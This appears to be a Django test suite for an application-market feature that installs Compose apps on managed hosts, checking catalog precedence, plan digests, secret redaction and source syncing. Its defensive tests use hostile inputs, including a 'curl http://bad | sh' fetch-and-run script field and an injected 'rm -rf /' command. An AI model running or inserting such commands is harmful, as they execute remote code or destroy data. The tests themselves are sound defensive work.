from __future__ import annotations

from unittest.mock import patch

from django.contrib.auth import get_user_model
from django.test import TestCase

from host_management.models import HostGroup, ManagedHost

from .models import ApplicationDefinition, ApplicationInstallation, ApplicationSource, ApplicationTask
from .services import catalog, plans, sources, targets


class ApplicationMarketCatalogTests(TestCase):
    def test_builtin_catalog_loads_safe_compose_apps(self):
        apps = catalog.load_catalog()

        nginx = next(item for item in apps if item["appId"] == "nginx")
        self.assertEqual(nginx["source"], "builtin")
        self.assertEqual(nginx["installMode"], "compose")
        self.assertIn("install", nginx["capabilities"])
        self.assertNotIn("script", nginx)

    def test_builtin_definition_wins_over_remote_definition(self):
        ApplicationDefinition.objects.create(
            app_id="nginx",
            name="Remote Nginx",
            category="remote",
            description="should not override",
            icon="remote",
            version="99.0.0",
            source="remote",
            install_mode="compose",
            requirements={},
            config_schema=[],
            manifest={"compose": {"services": {"evil": {"image": "evil:latest"}}}},
            capabilities=["install"],
            checksum="remote",
        )

        nginx = next(item for item in catalog.load_catalog() if item["appId"] == "nginx")

        self.assertEqual(nginx["source"], "builtin")
        self.assertNotEqual(nginx["name"], "Remote Nginx")

    def test_remote_payload_rejects_script_injection_fields(self):
        with self.assertRaises(ValueError):
            sources.normalize_remote_catalog(
                [
                    {
                        "appId": "bad-app",
                        "name": "Bad",
                        "category": "web",
                        "description": "bad",
                        "icon": "bad",
                        "version": "1.0.0",
                        "installMode": "compose",
                        "script": "curl http://bad | sh",
                    }
                ]
            )


class ApplicationMarketApiTests(TestCase):
    def setUp(self):
        self.user = get_user_model().objects.create_user(username="operator", password="pass", is_staff=True)
        self.client.force_login(self.user)
        self.group = HostGroup.objects.create(name="Default")
        self.linux = ManagedHost.objects.create(
            name="linux-1",
            group=self.group,
            private_ip="10.0.0.11",
            login_user="root",
            login_password="secret",
            os="ubuntu",
            verified=True,
            verify_status="verified",
        )
        self.windows = ManagedHost.objects.create(
            name="win-1",
            group=self.group,
            private_ip="10.0.0.12",
            login_user="administrator",
            login_password="secret",
            os="windows",
            verified=True,
            verify_status="verified",
        )

    def test_catalog_and_targets_endpoints_return_market_payloads(self):
        catalog_response = self.client.get("/api/application-market/catalog/")
        targets_response = self.client.get("/api/application-market/targets/")

        self.assertEqual(catalog_response.status_code, 200)
        self.assertTrue(any(item["appId"] == "nginx" for item in catalog_response.json()["apps"]))
        self.assertEqual(targets_response.status_code, 200)
        target_ids = {item["id"] for item in targets_response.json()["targets"]}
        self.assertIn("local", target_ids)
        self.assertIn(f"host:{self.linux.id}", target_ids)
        self.assertIn(f"host:{self.windows.id}", target_ids)

    def test_desktop_task_list_filters_the_exact_target_before_pagination(self):
        target = f'host:{self.linux.id}'
        for key in [target, target + '0', 'local']:
            ApplicationTask.objects.create(app_id='nginx', app_name='Nginx', action='install', target_key=key, target_type='managed_host', created_by=self.user)
        response = self.client.get('/api/application-market/tasks/', {'target': target, 'pageSize': 1})
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['total'], 1)
        self.assertEqual(response.json()['results'][0]['targetKey'], target)

    def test_windows_target_cannot_preview_docker_install(self):
        response = self.client.post(
            "/api/application-market/preview/",
            data={"appId": "nginx", "target": f"host:{self.windows.id}", "action": "install", "config": {}},
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 400)
        self.assertIn("Windows", response.json()["error"])

    @patch("application_market.services.targets.probe_target")
    def test_preview_returns_digest_and_ignores_client_command(self, probe_target):
        probe_target.return_value = {
            "docker": True,
            "compose": True,
            "supported": True,
            "os": "linux",
            "arch": "x86_64",
            "ports": [],
            "containers": [],
        }

        response = self.client.post(
            "/api/application-market/preview/",
            data={
                "appId": "nginx",
                "target": "local",
                "action": "install",
                "config": {"adminPassword": "secret-value"},
                "command": "rm -rf /",
            },
            content_type="application/json",
        )

        payload = response.json()
        self.assertEqual(response.status_code, 200)
        self.assertTrue(payload["planDigest"])
        self.assertNotIn("rm -rf", str(payload))
        self.assertNotIn("secret-value", str(payload))

    @patch("application_market.services.runner.start_application_task")
    @patch("application_market.services.targets.probe_target")
    def test_task_create_requires_preview_digest_and_redacts_sensitive_config(self, probe_target, start_task):
        probe_target.return_value = {
            "docker": True,
            "compose": True,
            "supported": True,
            "os": "linux",
            "arch": "x86_64",
            "ports": [],
            "containers": [],
        }
        preview = self.client.post(
            "/api/application-market/preview/",
            data={
                "appId": "nginx",
                "target": "local",
                "action": "install",
                "config": {"adminPassword": "secret-value"},
            },
            content_type="application/json",
        ).json()

        response = self.client.post(
            "/api/application-market/tasks/",
            data={
                "appId": "nginx",
                "target": "local",
                "action": "install",
                "config": {"adminPassword": "secret-value"},
                "planDigest": preview["planDigest"],
                "command": "rm -rf /",
            },
            content_type="application/json",
        )
        task = ApplicationTask.objects.get()

        self.assertEqual(response.status_code, 201)
        self.assertEqual(task.action, "install")
        self.assertNotIn("secret-value", task.log_output)
        self.assertNotIn("changed", task.log_output)
        self.assertNotIn("rm -rf", task.plan)
        start_task.assert_called_once_with(task.id)

    @patch.object(sources, "fetch_remote_json")
    def test_static_source_is_read_only_and_keeps_last_good_index(self, fetch):
        base = "/api/application-market/"
        source = self.client.post(base + "sources/", {
            "name": "example", "url": "https://example.org/store/source.json",
        }, content_type="application/json")
        self.assertEqual(source.status_code, 201)
        identity = {"schemaVersion": 1, "sourceId": "example", "revision": "r1", "appCount": 1}
        root = {**identity, "index": "source/index.json"}
        item = {
            "key": "nginx", "name": "Nginx", "id": "example/nginx", "categories": ["Server"],
            "manifest": "apps/nginx.json", "latestVersion": None,
        }
        versions = [{"version": "beta", "architectures": ["amd64"]}]
        fetch.side_effect = [root, {**identity, "catalog": [item]}, {**identity, **item, "versions": versions}]
        self.client.post(base + "sources/sync/")
        response = self.client.get(base + "apps/example.nginx/").json()
        self.assertEqual(response["versions"], versions)
        self.assertIsNone(response["version"])
        self.assertEqual(response["capabilities"], [])
        fetch.assert_called_with("https://example.org/store/source/apps/nginx.json", linked=True)
        with self.assertRaisesMessage(ValueError, "not supported"):
            plans.build_plan("example.nginx", "local", "install")
        fetch.side_effect = [{**identity, **item, "versions": [{"version": "beta", "architectures": [None]}]}]
        self.assertEqual(self.client.get(base + "apps/example.nginx/").status_code, 400)
        fetch.side_effect = OSError("offline")
        failed = self.client.post(base + "sources/sync/").json()["results"][0]
        self.assertEqual(failed["error"], "offline")
        self.assertEqual(failed["synced"], 0)
        self.assertEqual(len(self.client.get(base + "catalog/?source=example").json()["apps"]), 1)
        self.client.put(base + f"sources/{source.json()['id']}/", {"enabled": False}, content_type="application/json")
        self.assertEqual(self.client.get(base + "catalog/?source=example").json()["apps"], [])

    @patch.object(sources, "fetch_remote_json")
    def test_source_management_validates_changes_and_cleans_cached_apps(self, fetch):
        base = "/api/application-market/sources/"
        payload = {"name": "Local", "url": "http://127.0.0.1:18787/catalog.json"}
        created = self.client.post(base, payload, content_type="application/json")
        self.assertEqual(created.status_code, 201)
        self.assertEqual(self.client.post(base, payload, content_type="application/json").status_code, 400)
        source_id = created.json()["id"]
        url = f"{base}{source_id}/"
        invalid = self.client.put(url, {"url": "ftp://example.org/apps"}, content_type="application/json")
        self.assertEqual(invalid.status_code, 400)
        ApplicationSource.objects.create(name="Other", url="https://example.org/other.json")
        fetch.return_value = [{"appId": "demo", "name": "Demo", "category": "web"}]
        sync = self.client.post(base + "sync/", {"sourceId": source_id}, content_type="application/json")
        self.assertEqual(sync.json()["results"][0]["synced"], 1)
        fetch.assert_called_once_with(payload["url"])
        self.client.put(url, {"name": "Renamed", "enabled": False}, content_type="application/json")
        self.assertFalse(any(app["appId"] == "demo" for app in catalog.load_catalog()))
        self.assertTrue(ApplicationDefinition.objects.filter(source="Renamed", app_id="demo").exists())
        self.assertEqual(self.client.delete(url).status_code, 204)
        self.assertFalse(ApplicationDefinition.objects.filter(app_id="demo").exists())
        self.assertTrue(ApplicationSource.objects.filter(name="Other").exists())

    def test_stale_sync_cannot_overwrite_an_edited_source(self):
        source = ApplicationSource.objects.create(name="Test", url="https://example.org/old.json")
        other = ApplicationSource.objects.get(pk=source.pk)
        other.url = "https://example.org/new.json"
        other.save()
        with patch.object(sources, "fetch_remote_json", return_value=[]):
            self.assertTrue(sources.sync_remote_source(source)["error"])
        source.refresh_from_db()
        self.assertEqual(source.url, other.url)
        self.assertIsNone(source.last_synced_at)

    def test_sources_endpoints_manage_and_sync_remote_sources(self):
        source = ApplicationSource.objects.create(name="remote", source_type="remote", url="https://example.invalid/apps.json")

        list_response = self.client.get("/api/application-market/sources/")
        update_response = self.client.put(
            f"/api/application-market/sources/{source.id}/",
            data={"enabled": False},
            content_type="application/json",
        )

        self.assertEqual(list_response.status_code, 200)
        self.assertEqual(list_response.json()["sources"][0]["name"], "remote")
        self.assertEqual(update_response.status_code, 200)
        self.assertFalse(update_response.json()["enabled"])
